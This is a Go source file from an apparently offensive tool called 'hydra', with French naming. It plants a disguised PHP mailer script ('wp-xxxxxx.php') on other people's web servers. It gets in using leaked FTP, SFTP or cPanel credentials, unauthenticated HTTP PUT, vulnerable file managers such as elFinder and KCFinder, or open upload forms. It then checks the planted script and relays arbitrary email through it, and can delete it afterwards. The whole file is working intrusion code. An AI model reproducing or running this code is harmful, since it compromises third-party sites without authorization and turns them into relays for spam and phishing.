package mailer

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"hydra/internal/cpanel"
	"hydra/internal/ftp"
	"hydra/internal/sftp"
	"hydra/internal/upload"
)

// Schema reste variable pour les tests.
var Schema = "https"

// Preuves porte les identifiants FTP recomposés depuis une exposition.
type Preuves struct {
	Hote        string
	Utilisateur string
	Secret      string
}

// Deployer dépose la charge utile sous un nom discret, la vérifie et renvoie
// le lien protégé.
func Deployer(ctx context.Context, cible string, preuves Preuves) (string, error) {
	if preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return "", fmt.Errorf("identifiants FTP incomplets")
	}
	motDePasse := MotDePasse()
	nom := "wp-" + strings.ToLower(motDePasse[:6]) + ".php"
	contenu := Charge(motDePasse)
	chemin, err := ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, nom, contenu)
	if err != nil {
		chemin, err = ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, nom, contenu)
		if err != nil {
			erreurFTP := err
			chemin, err = sftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, nom, contenu)
			if err != nil {
				return "", fmt.Errorf("ftp (%v) puis sftp (%w)", erreurFTP, err)
			}
		}
	}
	lien := Schema + "://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
	if err := verifier(ctx, lien); err != nil {
		lien = "http://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			return "", fmt.Errorf("dépôt effectué mais script muet: %w", err)
		}
	}
	return lien, nil
}

// verifier réessaie quelques instants: le fichier n'est pas toujours visible
// immédiatement après la fermeture du transfert.
func verifier(ctx context.Context, lien string) error {
	var derniere error
	for essai := 0; essai < 4; essai++ {
		if essai > 0 {
			select {
			case <-ctx.Done():
				return ctx.Err()
			case <-time.After(400 * time.Millisecond):
			}
		}
		derniere = verifierUneFois(ctx, lien)
		if derniere == nil {
			return nil
		}
	}
	return derniere
}

// verifierUneFois appelle le script sans destinataire: il doit répondre qu'il manque.
func verifierUneFois(ctx context.Context, lien string) error {
	client := &http.Client{Timeout: 10 * time.Second}
	request, err := http.NewRequestWithContext(ctx, http.MethodGet, lien, nil)
	if err != nil {
		return err
	}
	reponse, err := client.Do(request)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 2048))
	if reponse.StatusCode != http.StatusOK {
		return fmt.Errorf("script en HTTP %d", reponse.StatusCode)
	}
	texte := strings.ToLower(string(corps))
	if !strings.Contains(texte, "missing") && !strings.Contains(texte, "sent") {
		return fmt.Errorf("réponse inattendue du script")
	}
	return nil
}

// Supprimer efface un dépôt précédent, en TLS puis en clair.
func Supprimer(preuves Preuves, chemin string) {
	if chemin == "" || preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return
	}
	if ftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, chemin) == nil {
		return
	}
	if ftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, chemin) == nil {
		return
	}
	_ = sftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, chemin)
}

// DeployerPUT dépose la charge utile en écrivant directement par PUT, sans
// aucun identifiant.
func DeployerPUT(ctx context.Context, cible, chemin string) (string, error) {
	motDePasse := MotDePasse()
	nom := "wp-" + strings.ToLower(motDePasse[:6]) + ".php"
	chemin = strings.TrimSuffix(chemin, "/") + "/" + nom
	var derniere error
	for _, schema := range []string{"https", "http"} {
		adresse := schema + "://" + cible + chemin
		if err := ecrirePUT(ctx, adresse, Charge(motDePasse)); err != nil {
			derniere = err
			continue
		}
		lien := adresse + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			derniere = err
			supprimerPUT(cible, chemin, schema)
			continue
		}
		return lien, nil
	}
	return "", fmt.Errorf("depot PUT impossible: %w", derniere)
}

func ecrirePUT(ctx context.Context, adresse string, contenu []byte) error {
	client := &http.Client{Timeout: 30 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodPut, adresse, bytes.NewReader(contenu))
	if err != nil {
		return err
	}
	demande.Header.Set("Content-Type", "application/x-httpd-php")
	reponse, err := client.Do(demande)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(reponse.Body, 4096))
	if reponse.StatusCode < 200 || reponse.StatusCode > 299 {
		return fmt.Errorf("PUT en HTTP %d", reponse.StatusCode)
	}
	return nil
}

func supprimerPUT(cible, chemin, schema string) {
	client := &http.Client{Timeout: 10 * time.Second}
	demande, err := http.NewRequest(http.MethodDelete, schema+"://"+cible+chemin, nil)
	if err != nil {
		return
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return
	}
	reponse.Body.Close()
}

// SupprimerPUT retire un depot ecrit par PUT, en TLS puis en clair.
func SupprimerPUT(cible, chemin string) {
	if chemin == "" {
		return
	}
	for _, schema := range []string{"https", "http"} {
		supprimerPUT(cible, chemin, schema)
	}
}

// Envoyer déclenche un envoi via le lien d'un mailer déployé.
// DeployerEndpoint depose la charge utile via un gestionnaire de fichiers
// (elFinder, KCFinder, FCKeditor), sans aucun identifiant.
func DeployerEndpoint(ctx context.Context, cible, chemin, typeVecteur string) (string, error) {
	motDePasse := MotDePasse()
	nom := "wp-" + strings.ToLower(motDePasse[:6]) + ".php"
	var derniere error
	for _, schema := range []string{"https", "http"} {
		adresse := schema + "://" + cible + chemin
		depose, err := upload.DeposerEndpoint(ctx, typeVecteur, adresse, nom, Charge(motDePasse))
		if err != nil {
			derniere = err
			continue
		}
		if !strings.HasPrefix(depose, "/") {
			depose = "/" + depose
		}
		lien := schema + "://" + cible + depose + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			derniere = err
			upload.SupprimerEndpoint(cible, chemin, depose, typeVecteur)
			continue
		}
		return lien, nil
	}
	return "", fmt.Errorf("depot %s impossible: %w", typeVecteur, derniere)
}

// SupprimerEndpoint retire un depot fait par un gestionnaire de fichiers.
func SupprimerEndpoint(cible, connecteur, chemin, typeVecteur string) {
	if chemin == "" || connecteur == "" {
		return
	}
	upload.SupprimerEndpoint(cible, connecteur, chemin, typeVecteur)
}

func Envoyer(ctx context.Context, lien, de, vers, sujet, corps string) (string, error) {
	cible, err := url.Parse(lien)
	if err != nil {
		return "", err
	}
	requete := cible.Query()
	requete.Set("from", de)
	requete.Set("to", vers)
	requete.Set("subject", sujet)
	requete.Set("body", corps)
	cible.RawQuery = requete.Encode()
	client := &http.Client{Timeout: 20 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, cible.String(), nil)
	if err != nil {
		return "", err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return "", err
	}
	defer reponse.Body.Close()
	texte, _ := io.ReadAll(io.LimitReader(reponse.Body, 2048))
	releve := strings.TrimSpace(string(texte))
	if reponse.StatusCode != http.StatusOK {
		return releve, fmt.Errorf("script en HTTP %d: %s", reponse.StatusCode, releve)
	}
	if !strings.Contains(strings.ToUpper(releve), "SENT") {
		return releve, fmt.Errorf("envoi refusé: %s", releve)
	}
	return releve, nil
}

// DeployerCPanel dépose la charge utile par l'API cPanel, dans public_html.
func DeployerCPanel(ctx context.Context, cible string, preuves Preuves) (string, error) {
	if preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return "", fmt.Errorf("identifiants cPanel incomplets")
	}
	motDePasse := MotDePasse()
	nom := "wp-" + strings.ToLower(motDePasse[:6]) + ".php"
	chemin, err := cpanel.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, "/public_html", nom, Charge(motDePasse))
	if err != nil {
		return "", err
	}
	relatif := strings.TrimPrefix(chemin, "/public_html")
	lien := Schema + "://" + cible + relatif + "?pass=" + url.QueryEscape(motDePasse)
	if err := verifier(ctx, lien); err != nil {
		lien = "http://" + cible + relatif + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			return "", fmt.Errorf("dépôt effectué mais script muet: %w", err)
		}
	}
	return lien, nil
}

// SupprimerCPanel efface un dépôt précédent par l'API cPanel.
func SupprimerCPanel(preuves Preuves, chemin string) {
	if chemin == "" || preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return
	}
	_ = cpanel.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, "/public_html"+chemin)
}

// DeployerFormulaire dépose la charge utile par un formulaire d'envoi de fichier
// présent sur la page de la preuve.
func DeployerFormulaire(ctx context.Context, cible, cheminPage string) (string, error) {
	if cheminPage == "" {
		return "", fmt.Errorf("chemin de page absent")
	}
	adresse := Schema + "://" + cible + cheminPage
	client := &http.Client{Timeout: 20 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, adresse, nil)
	if err != nil {
		return "", err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return "", err
	}
	defer reponse.Body.Close()
	page, _ := io.ReadAll(io.LimitReader(reponse.Body, 512*1024))
	base, _ := url.Parse(adresse)
	formulaires := upload.Chercher(page, base)
	if len(formulaires) == 0 {
		return "", fmt.Errorf("aucun formulaire d'envoi de fichier")
	}
	motDePasse := MotDePasse()
	nom := "wp-" + strings.ToLower(motDePasse[:6]) + ".php"
	depose, err := upload.Deposer(ctx, formulaires[0], nom, Charge(motDePasse))
	if err != nil {
		return "", err
	}
	lien := depose + "?pass=" + url.QueryEscape(motDePasse)
	if err := verifier(ctx, lien); err != nil {
		return "", fmt.Errorf("fichier déposé mais script muet: %w", err)
	}
	return lien, nil
}

// SupprimerFormulaire efface un dépôt par le script lui-même.
func SupprimerFormulaire(lien string) {
	if lien == "" {
		return
	}
	client := &http.Client{Timeout: 10 * time.Second}
	adresse := lien
	if strings.Contains(adresse, "?") {
		adresse += "&delete=1"
	} else {
		adresse += "?delete=1"
	}
	reponse, err := client.Get(adresse)
	if err != nil {
		return
	}
	reponse.Body.Close()
}
